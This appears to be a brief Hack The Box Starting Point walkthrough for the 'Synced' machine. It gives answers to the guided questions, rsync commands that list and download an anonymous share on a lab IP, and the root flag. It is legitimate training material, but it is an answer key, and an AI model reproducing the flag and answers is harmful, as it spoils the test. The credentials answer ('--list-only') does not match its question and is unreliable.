# Hack The Box - Starting Point - Synced


## What is the default port for rsync?

873

## How many TCP ports are open on the remote host?

1

## What is the protocol version used by rsync on the remote machine?

31

## What is the most common command name on Linux to interact with rsync?

rsync

## What credentials do you have to pass to rsync in order to use anonymous authentication? anonymous:anonymous, anonymous, None, rsync:rsync

--list-only

## Root Flag

First we connect to see the available shares


rsync --list-only rsync://10.129.228.37/

rsync -av rsync://10.129.228.37/public

rsync -av rsync://10.129.228.37/public/flag.txt .

- Root Flag: 72eaf5344ebb84908ae543a719830519


